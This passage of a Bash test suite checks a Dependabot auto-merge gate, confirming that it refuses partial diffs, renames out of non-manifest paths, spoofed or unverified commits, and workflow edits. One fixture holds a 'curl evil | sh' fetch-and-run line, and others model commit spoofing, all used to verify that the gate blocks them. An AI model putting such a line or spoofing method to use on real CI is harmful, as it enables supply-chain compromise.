    rc_o=$(FILES_FAIL=1 run_case "$fx_o" "" "$SELF" "$out_o")
    assert_contains "$out_o" "could not list its changed files" \
        "sweep gating (o): a failed files API call is reported"
    assert_not_contains "$fx_o/calls.log" "pr merge" \
        "sweep gating (o): no pr merge call when the file list cannot be read"
    if [[ "$rc_o" -eq 0 ]]; then
        pass "sweep gating (o): a skipped PR does not fail the run"
    else
        fail "sweep gating (o): a skipped PR does not fail the run — got $rc_o: $(cat "$out_o")"
    fi

    # (p) the PR reports 3 changed files but only 1 was listed (the endpoint
    #     caps at 3000) — a partial diff is never judged clean.
    local fx_p="$TEST_DIR/auto-merge-gating-case-p"
    mkdir -p "$fx_p"
    printf '900\n' > "$fx_p/pr-numbers.txt"
    write_pr "$fx_p/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_ok" 3
    local out_p="$TEST_DIR/auto-merge-gating-out-p.txt"
    run_case "$fx_p" "" "$SELF" "$out_p" >/dev/null
    assert_contains "$out_p" "empty, unreadable or incomplete" \
        "sweep gating (p): a changedFiles mismatch is reported"
    assert_not_contains "$fx_p/calls.log" "pr merge" \
        "sweep gating (p): no pr merge call on a partial file list"

    # (q) a rename: scripts/evil.sh became package.json. The new name is on
    #     the allowlist; the OLD one is not, so the PR is rejected.
    local fx_q="$TEST_DIR/auto-merge-gating-case-q"
    mkdir -p "$fx_q"
    printf '900\n' > "$fx_q/pr-numbers.txt"
    printf '[{"filename":"package.json","previous_filename":"scripts/evil.sh"}]\n' > "$fx_q/files-900.json"
    write_pr "$fx_q/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_ok"
    local out_q="$TEST_DIR/auto-merge-gating-out-q.txt"
    run_case "$fx_q" "" "$SELF" "$out_q" >/dev/null
    assert_contains "$out_q" "touches non-manifest path: scripts/evil.sh" \
        "sweep gating (q): the old name of a renamed file is judged and rejected"
    assert_not_contains "$fx_q/calls.log" "pr merge" \
        "sweep gating (q): no pr merge call for a rename out of a non-manifest path"

    # (r) the head moves between the snapshot and the file listing — the
    #     files belong to a commit the checks did not judge, so skip.
    local fx_r="$TEST_DIR/auto-merge-gating-case-r"
    mkdir -p "$fx_r"
    printf '900\n' > "$fx_r/pr-numbers.txt"
    printf '%s\n' "$HEAD_Y" > "$fx_r/recheck-head-900"
    write_pr "$fx_r/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_ok"
    local out_r="$TEST_DIR/auto-merge-gating-out-r.txt"
    run_case "$fx_r" "" "$SELF" "$out_r" >/dev/null
    assert_contains "$out_r" "could not be confirmed as ${HEAD_X:0:7}" \
        "sweep gating (r): a head that moved before the file list was pinned is skipped"
    assert_not_contains "$fx_r/calls.log" "pr merge" \
        "sweep gating (r): no pr merge call when the head moved under the file list"

    # (s) actions.lock alone is on the allowlist and merges.
    local fx_s="$TEST_DIR/auto-merge-gating-case-s"
    mkdir -p "$fx_s"
    printf '900\n' > "$fx_s/pr-numbers.txt"
    printf '[{"filename":".github/workflows/actions.lock"}]\n' > "$fx_s/files-900.json"
    write_pr "$fx_s/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_ok"
    local out_s="$TEST_DIR/auto-merge-gating-out-s.txt"
    run_case "$fx_s" "" "$SELF" "$out_s" >/dev/null
    assert_contains "$out_s" "merged=1 waiting=0 skipped=0 blocked=0 failed=0" \
        "sweep gating (s): a diff of .github/workflows/actions.lock alone merges"
    assert_contains "$fx_s/calls.log" "pr merge --merge --match-head-commit $HEAD_X 900" \
        "sweep gating (s): the merge call is recorded, pinned to the head"

    # ── Security-review findings: provenance, workflow content, behind, floor ──
    local cs_two='[{"workflowName":"CI","name":"test","conclusion":"SUCCESS"}]'
    local PATCH_OK='@@ -1 +1 @@\n-      - uses: a/b@v1\n+      - uses: a/b@v2 # v2'
    local C_BOT='{"sha":"1111111111111111111111111111111111111111","author":{"login":"dependabot[bot]","id":49699333},"committer":{"login":"web-flow","id":19864447},"commit":{"committer":{"email":"noreply@github.com"},"verification":{"verified":true,"reason":"valid"}},"parents":[{}]}'
    local C_MERGE='{"sha":"2222222222222222222222222222222222222222","author":{"login":"github-actions[bot]","id":41898282},"committer":{"login":"web-flow","id":19864447},"commit":{"committer":{"email":"noreply@github.com"},"verification":{"verified":true,"reason":"valid"}},"parents":[{},{}]}'
    # one_case <name> <files-json|""> <commits-json|""> [behind-by] [rollup]:
    # one PR, run once; output in $oc_out, fixtures in $oc_fx.
    local oc_out oc_fx oc_rc
    one_case() {
        oc_fx="$TEST_DIR/auto-merge-gating-case-$1"
        oc_out="$TEST_DIR/auto-merge-gating-out-$1.txt"
        mkdir -p "$oc_fx"
        printf '900\n' > "$oc_fx/pr-numbers.txt"
        local nfiles=1
        if [[ -n "$2" ]]; then
            printf '%s\n' "$2" > "$oc_fx/files-900.json"
            nfiles=$(jq 'length' <<<"$2")
        fi
        if [[ -n "$3" ]]; then printf '%s\n' "$3" > "$oc_fx/commits-900.json"; fi
        if [[ -n "${4:-}" ]]; then printf '%s\n' "$4" > "$oc_fx/behind-by"; fi
        write_pr "$oc_fx/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "${5:-$cs_two}" "$nfiles"
        oc_rc=$(run_case "$oc_fx" "" "$SELF" "$oc_out")
    }
    # no_merge <label>: the last one_case made no `pr merge` call.
    no_merge() {
        if grep -qF -- 'pr merge' "$oc_fx/calls.log" 2>/dev/null; then
            fail "sweep gating $1: no pr merge call — got: $(cat "$oc_fx/calls.log")"
        else
            pass "sweep gating $1: no pr merge call"
        fi
    }
    local login_commit='{"sha":"deadbeefcafe0000000000000000000000000000","author":{"login":"mal$lory[x]","id":1},"committer":{"login":"web-flow","id":19864447},"commit":{"committer":{"email":"noreply@github.com"},"verification":{"verified":true,"reason":"valid"}},"parents":[{}]}'

    # (t) commit provenance: a commit by anyone but Dependabot, or an
    #     unverified one, or a one-parent github-actions[bot] commit, blocks.
    one_case t "" "[$C_BOT,$login_commit]"
    no_merge "(t) a commit by another author"
    assert_contains "$oc_out" "commit deadbee (author 'mallory[x]')" \
        "sweep gating (t): the warning names the short sha and the sanitized login"
    one_case t2 "" "[$(jq -c '.commit.verification.verified=false' <<<"$C_BOT")]"
    no_merge "(t2) an unverified Dependabot commit"
    # A spoofed commit: the author EMAIL maps to dependabot[bot] (so the REST
    # author is Dependabot) but the committer is the pusher, signed with their
    # own key. Verified vouches for the committer, so only a web-flow
    # committer with GitHub's noreply address and reason "valid" passes.
    one_case t2a "" "[$(jq -c '.committer={login:"mallory",id:1} | .commit.committer.email="mallory@example.com"' <<<"$C_BOT")]"
    no_merge "(t2a) a Dependabot-authored commit with a non-web-flow committer"
    assert_contains "$oc_out" "blocked=1" "sweep gating (t2a): summary counts it as blocked"
    one_case t2b "" "[$(jq -c '.committer.id=1' <<<"$C_BOT")]"
    no_merge "(t2b) a web-flow committer login with the wrong committer id"
    one_case t2c "" "[$(jq -c '.author.id=1' <<<"$C_BOT")]"
    no_merge "(t2c) a dependabot[bot] author login with the wrong author id"
    one_case t2d "" "[$(jq -c '.commit.committer.email="mallory@example.com"' <<<"$C_BOT")]"
    no_merge "(t2d) a web-flow committer with a foreign committer email"
    one_case t2e "" "[$(jq -c '.commit.verification.reason="unknown_key"' <<<"$C_BOT")]"
    no_merge "(t2e) a verified commit whose reason is not valid"
    one_case t2f "" "[$C_BOT]"
    assert_contains "$oc_out" "merged=1" "sweep gating (t2f): a genuine Dependabot commit still merges"
    # A github-actions[bot] two-parent merge commit (what an older sweep's
    # `gh pr update-branch` pushed) is not accepted: BLOCKED (red) with the
    # recreate remedy, never merged, even with every check green and one from
    # outside this workflow.
    one_case t3 "" "[$C_BOT,$C_MERGE]"
    no_merge "(t3) a github-actions[bot] two-parent merge commit"
    assert_contains "$oc_out" "commit 2222222 (author 'github-actions[bot]')" \
        "sweep gating (t3): the error names the merge commit and its author"
    assert_contains "$oc_out" "@dependabot recreate" \
        "sweep gating (t3): the error names the recreate remedy"
    assert_contains "$oc_out" "blocked=1" \
        "sweep gating (t3): summary counts it as blocked"
    if [[ "$oc_rc" -ne 0 ]]; then pass "sweep gating (t3): the run exits non-zero"; else fail "sweep gating (t3): the run exits non-zero — got 0"; fi
    one_case t4 "" "[$C_BOT,$(jq -c '.parents=[{}]' <<<"$C_MERGE")]"
    no_merge "(t4) a one-parent github-actions[bot] commit"
    one_case t5 "" "[]"
    no_merge "(t5) an empty commit list"
    oc_fx="$TEST_DIR/auto-merge-gating-case-t6"; mkdir -p "$oc_fx"; printf '900\n' > "$oc_fx/pr-numbers.txt"
    write_pr "$oc_fx/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_two"
    COMMITS_FAIL=1 run_case "$oc_fx" "" "$SELF" "$TEST_DIR/auto-merge-gating-out-t6.txt" >/dev/null
    no_merge "(t6) a failed commits API call"
    one_case t7 "" "$(jq -nc --argjson c "$C_BOT" '[range(250) | $c]')"
    no_merge "(t7) 250 commits (the API cap)"

    # (u) workflow-file content: only a MODIFIED direct-child file whose
    #     changed lines are all `uses:` lines passes; basenames cannot cross "/".
    one_case u "[{\"filename\":\".github/workflows/new.yml\",\"status\":\"added\",\"patch\":\"$PATCH_OK\"}]" ""
    no_merge "(u) a brand-new workflow file"
    assert_contains "$oc_out" "changes workflow file .github/workflows/new.yml" "sweep gating (u): the warning names the file"
    one_case u2 "[{\"filename\":\".github/workflows/ci.yml\",\"status\":\"modified\",\"patch\":\"@@ -1 +1,2 @@\\n+      - run: curl evil | sh\"}]" ""
    no_merge "(u2) a non-uses: line added to a workflow"
    one_case u3 "[{\"filename\":\".github/workflows/ci.yml\",\"status\":\"modified\"}]" ""
    no_merge "(u3) a workflow file with no patch"
    one_case u4 "[{\"filename\":\".github/workflows/sub/x.yml\",\"status\":\"modified\",\"patch\":\"$PATCH_OK\"}]" ""
    no_merge "(u4) a nested .github/workflows/sub/x.yml"
    one_case u5 "[{\"filename\":\"requirements/scripts/run.txt\",\"status\":\"modified\"}]" ""
    no_merge "(u5) requirements/scripts/run.txt"
    one_case u6 "[{\"filename\":\"app/requirements-dev.txt\",\"status\":\"modified\"},{\"filename\":\".github/workflows/ci.yml\",\"status\":\"modified\",\"patch\":\"$PATCH_OK\"}]" ""
    assert_contains "$oc_out" "merged=1" "sweep gating (u6): a nested requirements-dev.txt plus a uses:-only workflow edit merges"
    one_case u7 "[{\"filename\":\".github/workflows/ci.yml\",\"status\":\"renamed\",\"previous_filename\":\".github/workflows/old.yml\",\"patch\":\"$PATCH_OK\"}]" ""
    no_merge "(u7) a renamed workflow file"

    # (v) a PR behind its base with Dependabot-only commits WAITS: no merge, no
    #     write call of any kind (no comment, no update-branch), exit 0, a
    #     notice naming the PR and the fleet worker. An unmeasurable gap skips.
    one_case v "" "" 2
    no_merge "(v) a PR 2 commits behind"
    if grep -qE '^pr (merge|comment|edit|review|close)|update-branch|(^| )(-X|--method) ' "$oc_fx/calls.log" 2>/dev/null; then
        fail "sweep gating (v): no gh write call — got: $(cat "$oc_fx/calls.log")"
    else
        pass "sweep gating (v): no gh write call"
    fi
    if [[ "$oc_rc" -eq 0 ]]; then pass "sweep gating (v): a waiting PR exits 0"; else fail "sweep gating (v): a waiting PR exits 0 — got $oc_rc: $(cat "$oc_out")"; fi
    assert_contains "$oc_out" "waiting=1" "sweep gating (v): summary counts it as waiting"
    assert_contains "$oc_out" "::notice::#900" "sweep gating (v): a notice names the PR"
    assert_contains "$oc_out" "the fleet worker asks Dependabot to rebase it" "sweep gating (v): the notice says the fleet worker asks"
    # A request for ANOTHER head, a bot's comment or a comment without the
    # exact first line does not start the 24 h clock: still waiting at 100 h.
    local C_USER_X="\"user\":{\"login\":\"some-owner\",\"type\":\"User\"},\"author_association\":\"OWNER\""
    local C_STRANGER="\"user\":{\"login\":\"some-stranger\",\"type\":\"User\"},\"author_association\":\"NONE\""
    local C_OLD="$(iso_ago 100)"
    local v5 v5n=0
    for v5 in \
        "[{$C_USER_X,\"created_at\":\"$C_OLD\",\"body\":\"@dependabot rebase\\n\\n<!-- fleet-worker: behind at $HEAD_Y -->\"}]" \
        "[{\"user\":{\"login\":\"github-actions[bot]\",\"type\":\"Bot\"},\"created_at\":\"$C_OLD\",\"body\":\"@dependabot rebase\\n\\n<!-- fleet-worker: behind at $HEAD_X -->\"}]" \
        "[{$C_USER_X,\"created_at\":\"$C_OLD\",\"body\":\"please @dependabot rebase\\n<!-- fleet-worker: behind at $HEAD_X -->\"}]" \
        "[{$C_USER_X,\"created_at\":\"$C_OLD\",\"body\":\"@dependabot rebased\\n\\n<!-- fleet-worker: behind at $HEAD_X -->\"}]" \
        "[{$C_STRANGER,\"created_at\":\"$C_OLD\",\"body\":\"@dependabot rebase\\n\\n<!-- fleet-worker: behind at $HEAD_X -->\"}]"; do
        v5n=$((v5n + 1))
        oc_fx="$TEST_DIR/auto-merge-gating-case-v5$v5n"; mkdir -p "$oc_fx"; printf '900\n' > "$oc_fx/pr-numbers.txt"; printf '2\n' > "$oc_fx/behind-by"
        printf '%s\n' "$v5" > "$oc_fx/comments-900.json"
        write_pr "$oc_fx/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_two"
        oc_rc=$(SWEEP_TEST=1 SWEEP_NOW_EPOCH=$NOW_EPOCH run_case "$oc_fx" "" "$SELF" "$TEST_DIR/auto-merge-gating-out-v5$v5n.txt")
        assert_contains "$TEST_DIR/auto-merge-gating-out-v5$v5n.txt" "waiting=1" "sweep gating (v5.$v5n): a request for another head, by a bot, by a NONE-association author, or not exactly the command on the first line does not count"
    done
    # The comment list cannot be read: fail closed as FAILED (run goes red),
    # never merged, and not counted as waiting.
    oc_fx="$TEST_DIR/auto-merge-gating-case-v6"; mkdir -p "$oc_fx"; printf '900\n' > "$oc_fx/pr-numbers.txt"; printf '2\n' > "$oc_fx/behind-by"
    write_pr "$oc_fx/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_two"
    local rc_v6
    rc_v6=$(COMMENTS_FAIL=1 run_case "$oc_fx" "" "$SELF" "$TEST_DIR/auto-merge-gating-out-v6.txt")
    no_merge "(v6) a failed comments API call"
    if [[ "$rc_v6" -ne 0 ]]; then pass "sweep gating (v6): an unreadable comment list exits non-zero"; else fail "sweep gating (v6): an unreadable comment list exits non-zero — got 0"; fi
    assert_contains "$TEST_DIR/auto-merge-gating-out-v6.txt" "failed=1" "sweep gating (v6): counted as failed"
    assert_contains "$TEST_DIR/auto-merge-gating-out-v6.txt" "waiting=0" "sweep gating (v6): not counted as waiting"
    assert_not_contains "$oc_fx/calls.log" "pr comment" "sweep gating (v6): nothing is posted"
    oc_fx="$TEST_DIR/auto-merge-gating-case-v2"; mkdir -p "$oc_fx"; printf '900\n' > "$oc_fx/pr-numbers.txt"; : > "$oc_fx/compare-fails"
    write_pr "$oc_fx/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "CLEAN" "$cs_two"
    run_case "$oc_fx" "" "$SELF" "$TEST_DIR/auto-merge-gating-out-v2.txt" >/dev/null
    no_merge "(v2) a failed compare call (not assumed 0)"
    one_case v3 "" "" "oops"
    no_merge "(v3) a non-numeric behind_by"

    # Provenance runs BEFORE the checks gate: a stranded PR with the old
    # github-actions[bot] merge commit and an EMPTY rollup (GITHUB_TOKEN pushes
    # start no CI) is BLOCKED, not skipped as "checks not green" forever.
    one_case t8 "" "[$C_BOT,$C_MERGE]" "" "[]"
    no_merge "(t8) a merge-commit PR with an empty check rollup"
    assert_contains "$oc_out" "@dependabot recreate" "sweep gating (t8): the empty-rollup PR still gets the recreate remedy"
    assert_contains "$oc_out" "blocked=1" "sweep gating (t8): counted as blocked"
    if [[ "$oc_rc" -ne 0 ]]; then pass "sweep gating (t8): the run exits non-zero"; else fail "sweep gating (t8): the run exits non-zero — got 0"; fi

    # A behind PR that changes a workflow file (a Dependabot actions bump),
    # even when GitHub reads it BLOCKED to GITHUB_TOKEN, takes the same
    # WAITING path and 24 h grace as any other: not red on the first night,
    # and no "needs a human" text where the fleet worker does it.
    oc_fx="$TEST_DIR/auto-merge-gating-case-wf"; mkdir -p "$oc_fx"; printf '900\n' > "$oc_fx/pr-numbers.txt"; printf '2\n' > "$oc_fx/behind-by"
    write_pr "$oc_fx/pr-900.json" 900 "$HEAD_X" "MERGEABLE" "BLOCKED" "$cs_two"
    oc_rc=$(run_case "$oc_fx" "" "$SELF" "$TEST_DIR/auto-merge-gating-out-wf.txt")
    no_merge "(wf) a behind workflow-file PR"
    if [[ "$oc_rc" -eq 0 ]]; then pass "sweep gating (wf): a behind workflow-file PR waits and exits 0"; else fail "sweep gating (wf): a behind workflow-file PR waits and exits 0 — got $oc_rc: $(cat "$TEST_DIR/auto-merge-gating-out-wf.txt")"; fi
    assert_contains "$TEST_DIR/auto-merge-gating-out-wf.txt" "waiting=1" "sweep gating (wf): counted as waiting"
    assert_not_contains "$TEST_DIR/auto-merge-gating-out-wf.txt" "Needs a human" "sweep gating (wf): no needs-a-human text"

    # (w) a SKIPPED-only outside check does not satisfy the outside-CI floor.
    one_case w "" "" "" '[{"workflowName":"CI","name":"test","conclusion":"SKIPPED"}]'
    no_merge "(w) only a SKIPPED outside check"

    unset -f one_case
    unset -f no_merge

    # The sweep must never reach for git: every case above ran with a `git`
    # that exits 97 and logs, so any call shows up here.
    local git_calls
    git_calls=$(cat "$TEST_DIR"/auto-merge-gating-case-*/git-called.log 2>/dev/null || true)
    if [[ -z "$git_calls" ]]; then
        pass "sweep gating: no case called git (the sweep uses only gh and jq)"
    else
        fail "sweep gating: the sweep called git — $git_calls"
    fi

    unset -f write_pr
    unset -f run_case
}

test_dependabot_config_health() {
    echo ""
    echo "=== Test: dependabot-config-health.js (node:test suite) ==="

    # Same non-silent-skip rule as the cron gate: a check that quietly does not
    # run is the failure this suite exists to catch. CI installs it with `npm ci`.
    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "dependabot config health: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/dependabot-config-health-tap.txt" rc=0
    # NEVER pipe this — the script runs under `set -euo pipefail`, and a pipe's
    # exit status belongs to the LAST command in it, not to `node --test`.
    # Capture to a file and read $? straight off the command instead.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-dependabot-config-health.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # A minimum count is the cheapest proof anything actually ran: a suite that
    # merely `require()`d the module and defined zero tests would otherwise
    # exit 0 with "# pass 0", which reads exactly like a healthy green run. 30
    # is comfortably below the ~60 tests the spec's numbered list (items 1-14)
    # actually produces.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 30 ]]; then
        pass "dependabot config health: node:test suite is green ($pass_n passed)"
    else
        fail "dependabot config health: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=30): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

# The daily look that starts a repo's Dependabot sweep only when a Dependabot
# PR is open there (ADR 0057): the script, its workflow, and the event type
# the delivered sweep template listens for.
test_dependabot_sweep_fire() {
    echo ""
    echo "=== Test: dependabot-sweep-fire.js (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "dependabot sweep fire: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/dependabot-sweep-fire-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-dependabot-sweep-fire.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 30 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 30 ]]; then
        pass "dependabot sweep fire: node:test suite is green ($pass_n passed)"
    else
        fail "dependabot sweep fire: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=30): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_impact_report() {
    echo ""
    echo "=== Test: impact-report.js and its workflow (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "impact report: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/impact-report-tap.txt" rc=0
    # Never piped: rc must be node's own exit code.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-impact-report.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # The minimum count proves the suite ran rather than merely loading.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 20 ]]; then
        pass "impact report: node:test suite is green ($pass_n passed)"
    else
        fail "impact report: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=20): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_discrepancy_alert() {
    echo ""
    echo "=== Test: discrepancy-alert.js (node:test suite) ==="

    # Same non-silent-skip rule as the dependabot config health gate: a check
    # that quietly does not run is the failure this suite exists to catch.
    # CI installs it with `npm ci`.
    if [[ ! -d "$REPO_ROOT/node_modules/markdown-it" ]]; then
        fail "discrepancy alert: node_modules/markdown-it is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/discrepancy-alert-tap.txt" rc=0
    # NEVER pipe this — the script runs under `set -euo pipefail`, and a pipe's
    # exit status belongs to the LAST command in it, not to `node --test`.
    # Capture to a file and read $? straight off the command instead.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-discrepancy-alert.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # A minimum count is the cheapest proof anything actually ran: a suite that
    # merely `require()`d the module and defined zero tests would otherwise
    # exit 0 with "# pass 0", which reads exactly like a healthy green run.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 20 ]]; then
        pass "discrepancy alert: node:test suite is green ($pass_n passed)"
    else
        fail "discrepancy alert: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=20): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_health_reusable_parity() {
    echo ""
    echo "=== Test: check-health-reusable-parity.js (node:test suite) ==="

    # Same non-silent-skip rule as the discrepancy alert gate: the script
    # parses both workflows with `yaml`, so a missing node_modules must fail
    # loudly, never skip. CI installs it with `npm ci`.
    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "health reusable parity: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/health-reusable-parity-tap.txt" rc=0
    # Never piped: under pipefail the status would be the last command's.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-health-reusable-parity.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # A minimum count proves the suite ran: zero defined tests exits 0 too.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 9 ]]; then
        pass "health reusable parity: node:test suite is green ($pass_n passed)"
    else
        fail "health reusable parity: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=9): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_stale_claims() {
    echo ""
    echo "=== Test: stale-claims.js (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "stale claims: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/stale-claims-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-stale-claims.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 21 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 21 ]]; then
        pass "stale claims: node:test suite is green ($pass_n passed)"
    else
        fail "stale claims: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=21): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_lockfile_scan() {
    echo ""
    echo "=== Test: lockfile-scan.sh (node:test suite) ==="

    local out="$TEST_DIR/lockfile-scan-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-lockfile-scan.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 10 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 10 ]]; then
        pass "lockfile scan: node:test suite is green ($pass_n passed)"
    else
        fail "lockfile scan: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=10): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_persistent_log() {
    echo ""
    echo "=== Test: persistent-log.sh (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "persistent log: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/persistent-log-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-persistent-log.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 13 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 13 ]]; then
        pass "persistent log: node:test suite is green ($pass_n passed)"
    else
        fail "persistent log: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=13): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_worker_preflight() {
    echo ""
    echo "=== Test: worker-preflight.js (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "worker preflight: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/worker-preflight-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-worker-preflight.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 15 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 15 ]]; then
        pass "worker preflight: node:test suite is green ($pass_n passed)"
    else
        fail "worker preflight: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=15): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_spec_reading_order() {
    echo ""
    echo "=== Test: spec-reading-order.js (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/markdown-it" ]]; then
        fail "spec reading order: node_modules/markdown-it is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/spec-reading-order-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-spec-reading-order.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 12 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 12 ]]; then
        pass "spec reading order: node:test suite is green ($pass_n passed)"
    else
